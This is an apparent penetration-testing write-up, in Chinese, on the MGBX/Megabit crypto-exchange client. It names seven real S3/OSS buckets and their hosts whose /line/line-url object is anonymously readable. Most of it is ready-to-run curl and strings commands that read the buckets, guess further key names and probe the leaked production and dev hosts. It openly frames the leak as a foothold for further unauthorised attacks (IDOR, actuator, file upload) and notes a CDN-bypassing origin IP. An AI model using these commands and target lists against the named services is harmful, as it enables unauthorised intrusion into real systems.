# MGBX/Megabit 客户端硬编码 S3/OSS 桶：/line/line-url 匿名可读

## 一、结论

移动客户端 mega11 的 `libapp.so` 内置了 7 个对象存储桶名 + 固定对象键 `/line/line-url`。这些桶的单对象 ACL 为公共读，而 ListObjects 被禁 —— 典型的"已知键匿名可读"：

| # | 桶（访问域名） | 存储侧 | 结果 |
|---|---|---|---|
| 1 | `hashdev01.oss-cn-hangzhou.aliyuncs.com` | 阿里云 OSS 标准 | 200 / 线路 JSON |
| 2 | `hashdev01.s3.ap-east-1.amazonaws.com` | AWS S3 | 200 / 线路 JSON |
| 3 | `hash-111.s3.ap-east-1.amazonaws.com` | AWS S3 | 200 / 线路 JSON |
| 4 | `hhex.oss-cn-hangzhou.aliyuncs.com` | 阿里云 OSS 标准 | 200 / 线路 JSON |
| 5 | `megabit2.oss-cn-hangzhou.aliyuncs.com` | 阿里云 OSS 标准 | 200 / 线路 JSON |
| 6 | `megabit2.oss-accelerate.aliyuncs.com` | 阿里云 OSS 加速 | 200 / 线路 JSON |
| 7 | `mega-11.s3-accelerate.amazonaws.com` | AWS S3 加速 | 200 / 线路 JSON |

响应形态：

```json
{"code":0,"msg":"success","data":[
  {"en":"...","lineUrl":"https://<线路宿主>","otcUrl":"...","csUrl":"...","financialUrl":"...","isDel":false}
]}
```

## 二、泄露内容（按桶分层）

- **dev/test 面**（hashdev01 系）：临时隧道宿主 `https://<随机串>.lhr.life`（两条：一条 dev、一条 test）、dev 前端 `www.mgdevlab.com` 与 `global.mgdevlab.com`。
- **生产/白标面**（megabit2 / mega-11 / hhex 系）：`line0508.hashex.net`、`www.mg250.net`，以及两个 punycode 形式的中文白标域（形如 `<随机串>.xn--vhq8dv85bn58al9c.cn`）。
- 新线路宿主实测存活并直连同一后端：
  - `GET /uc/p/app/version?platform=android` → 200，`version=1.6.3`
  - `GET /pro/p/app/conf` → 200 / 4614B，含 `main_domain_name`、`apis_url`、`kyc_url`、`android_google_download`
  - `GET /futures/fapi/market/v1/public/time` → 200

conf 进一步暴露内部与第三方入口：`apidoc.mgbx.com`、KYC 第三方域、`hhex-1` 的 APK 对象键、客服/帮助中心域名。punycode 两宿主同族响应 4654B（`main_domain_name=https://www.mgbx.com`），与生产主站同一构建。

## 三、前置条件

1. 能上公网；桶的单对象 ACL 为公共读（本目标成立）。
2. 拿到桶名：黑盒只能猜；标准路径是从客户端 APK 逆向（`libapp.so` 里写死）或从前端 bundle / `/pro/p/app/conf` 里 grep。
3. 本机若有按 Host 分流的 HTTP 代理，必须 `--noproxy '*'`，否则会出现假 200 / 假 403。

## 四、复现步骤

### 1) 从客户端拿桶名与键名

```bash
# APK 解包后
unzip -o mega11.apk 'lib/*/libapp.so' -d apk/
strings apk/lib/*/libapp.so | grep -Ei '(oss|s3)[-.][a-z0-9-]+|amazonaws\.com|aliyuncs\.com'
strings apk/lib/*/libapp.so | grep -E 'line/line-url|/pro/p/app/conf|/uc/p/app/version'
```

### 2) 逐桶匿名读固定键（核心验证）

```bash
for u in \
  https://hashdev01.oss-cn-hangzhou.aliyuncs.com \
  https://hashdev01.s3.ap-east-1.amazonaws.com \
  https://hash-111.s3.ap-east-1.amazonaws.com \
  https://hhex.oss-cn-hangzhou.aliyuncs.com \
  https://megabit2.oss-cn-hangzhou.aliyuncs.com \
  https://megabit2.oss-accelerate.aliyuncs.com \
  https://mega-11.s3-accelerate.amazonaws.com ; do
  printf '%-58s ' "$u"
  curl -sS -k --noproxy '*' -o /tmp/l.json -w '%{http_code} %{size_download}\n' "$u/line/line-url"
  head -c 160 /tmp/l.json; echo
done
```

判据：HTTP 200 且 body 为 `{"code":0,...,"data":[...{"lineUrl":"https://..."}]}`。

### 3) 边界判定：确认不是整桶公开

```bash
# S3 风格
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://hashdev01.oss-cn-hangzhou.aliyuncs.com/?list-type=2&max-keys=5'
# OSS 风格
curl -sS -k --noproxy '*' -o /dev/null -w '%{http_code}\n' \
  'https://hashdev01.oss-cn-hangzhou.aliyuncs.com/?prefix=&delimiter=/'
```

本目标均 403 `AccessDenied` → 只有已知键可读，不能列举；不要在 List 上继续投入，改按客户端里出现的键名盲试（`/line/line-url-bak`、`/line/line-url-1..N`、`/pro/p/app/conf` 等）。

### 4) 把泄露线路当新入口（价值落点）

```bash
for h in <泄露的线路宿主1> <线路宿主2> <dev 前端域>; do
  echo "== $h"
  curl -sS -k "https://$h/uc/p/app/version?platform=android" | head -c 200; echo
  curl -sS -k "https://$h/pro/p/app/conf" -o "conf_$h.json" \
       -w '%{http_code} %{size_download}\n'
  curl -sS -k -o /dev/null -w '%{http_code}\n' \
       "https://$h/futures/fapi/market/v1/public/time"
done
```

同一后端的确认（任一条即可）：
- 多个域 `/pro/p/app/conf` 的 `sha256` 一致；
- `/futures/fapi/market/v3/api-docs` 的 paths 集零差集，仅 `servers[0].url` 不同。

## 五、判据表 / 常见失败原因

| 现象 | 含义 | 处置 |
|---|---|---|
| 200 + `{"code":0,...,"data":[{"lineUrl":...}]}` | 匿名读成立 | 记录线路表，转入新宿主探测 |
| 403 `AccessDenied`（单对象） | ACL 收紧或键名错 | 换桶、换域名形态（标准 vs accelerate）再试 |
| 404 `NoSuchKey` | 桶通、键不存在 | 换键名，不要据此判定桶不可读 |
| 403 只出现在 List | 正常，单对象仍可能可读 | 直接打已知键 |
| 200 但 body 是 HTML/SPA | 静态托管回落假阳性 | 看 Content-Type 与 body 是否真为业务 JSON |
| 本机代理下全 200 | 代理按 Host 分流造假 | 加 `--noproxy '*'` 或 `--resolve` 复核 |
| DNS 不解析 / 404 域名不合法 | 桶名与 region 不配对 | OSS=`bucket.oss-cn-<region>`，S3=`bucket.s3.<region>`，accelerate 是独立域名，四种都要试 |

## 六、影响边界

仅线路/前端/第三方配置泄露：无 AK/SK、无用户数据、无写入能力。价值在于拿到**新的生产同源入口**与白标资产清单，供后续未授权 IDOR、springdoc 文档、actuator、文件上传等面继续打。

## 七、同族参考（机制不同，结论互补）

- AEGET 系阿里云 OSS 标准桶 `aeget.oss-cn-hangzhou.aliyuncs.com` 同一键可读，泄露 dev 宿主 `aeget.linkdevnetwork.com`。
- AEGET 系 OSS 加速桶 `aeashfjhfkdlf.oss-accelerate.aliyuncs.com` 的 `line/line-url-bak` 泄露 sslip.io 直连源站 IP，可绕 CDN 侧人机校验。
- MGBX 白标站 `/futures/fapi/market` 的 springdoc 文档未授权（205+ 条 API）。
